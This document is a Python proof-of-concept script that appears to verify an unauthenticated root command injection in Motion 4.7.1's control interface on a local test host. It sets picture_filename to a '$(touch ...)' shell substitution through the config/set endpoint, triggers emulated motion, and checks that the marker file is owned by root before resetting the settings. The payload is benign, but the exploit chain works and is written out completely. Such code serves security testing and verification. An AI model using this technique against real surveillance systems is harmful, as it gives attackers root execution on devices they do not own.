#!/usr/bin/env python3
"""Verify the original unauthenticated Motion 4.7.1 control-interface root path."""
from __future__ import annotations

import subprocess
import time
import urllib.error
import urllib.request
from pathlib import Path

BASE = "http://127.0.0.1:7999"
MARKER_DIR = Path("/tmp/cctv-motion-control-2026")
MARKER = MARKER_DIR / "proof"


def set_config(name: str, value: str) -> str:
    # Match Motion 4.7.1's legacy URI parser: only encode the shell metacharacter and spaces.
    encoded_value = value.replace("$", "%24").replace(" ", "%20")
    query = f"{name}={encoded_value}"
    request = urllib.request.Request(
        f"{BASE}/1/config/set?{query}",
        headers={"User-Agent": "Mozilla/5.0"},
        method="GET",
    )
    try:
        with urllib.request.urlopen(request, timeout=8) as response:
            body = response.read().decode("utf-8", "replace")
            print(f"Motion control {name}: {body!r}", flush=True)
            return body
    except urllib.error.HTTPError as error:
        detail = error.read().decode("utf-8", "replace")
        raise RuntimeError(f"Motion control returned HTTP {error.code}: {detail}") from error


def main() -> None:
    MARKER_DIR.mkdir(mode=0o700, parents=True, exist_ok=True)
    MARKER_DIR.chmod(0o700)
    MARKER.unlink(missing_ok=True)

    cleanup_error = None
    try:
        set_config("picture_output", "on")
        set_config("picture_filename", f"$(touch {MARKER})")
        set_config("emulate_motion", "on")

        deadline = time.monotonic() + 45
        while time.monotonic() < deadline and not MARKER.exists():
            time.sleep(0.25)

        if not MARKER.exists():
            diagnostics = []
            for config_path in (
                Path("/etc/motioneye/motion.conf"),
                Path("/etc/motioneye/camera-1.conf"),
            ):
                if config_path.exists():
                    selected = [
                        line for line in config_path.read_text(encoding="utf-8", errors="replace").splitlines()
                        if line.startswith((
                            "camera ", "webcontrol_parms ", "netcam_url ",
                            "framerate ", "pre_capture ", "minimum_motion_frames ",
                            "picture_output ", "picture_filename ", "emulate_motion ",
                            "on_picture_save ",
                        ))
                    ]
                    diagnostics.append(f"{config_path}: " + " | ".join(selected))
            motion_log = Path("/var/log/motioneye/motion.log")
            if motion_log.exists():
                diagnostics.append("motion.log tail: " + "\n".join(motion_log.read_text(encoding="utf-8", errors="replace").splitlines()[-40:]))
            process_list = subprocess.run(
                ["/bin/sh", "-c", "ps -eo pid,user,args | grep '[m]otion'"],
                capture_output=True, text=True, check=False,
            )
            diagnostics.append("motion processes: " + process_list.stdout.strip())
            raise RuntimeError(
                "unauthenticated Motion control did not trigger on_picture_save; diagnostics="
                + " || ".join(diagnostics)
            )
        if MARKER.stat().st_uid != 0:
            raise RuntimeError("Motion control command injection did not execute as root")

    finally:
        try:
            set_config("emulate_motion", "off")
            set_config("picture_output", "off")
            set_config("picture_filename", "")
        except Exception as error:
            cleanup_error = error
        MARKER.unlink(missing_ok=True)
        try:
            MARKER_DIR.rmdir()
        except FileNotFoundError:
            pass

    if cleanup_error is not None:
        raise RuntimeError(f"Motion control configuration cleanup failed: {cleanup_error}") from cleanup_error

    print("Unauthenticated Motion 4.7.1 control-interface root path: PASS")


if __name__ == "__main__":
    main()
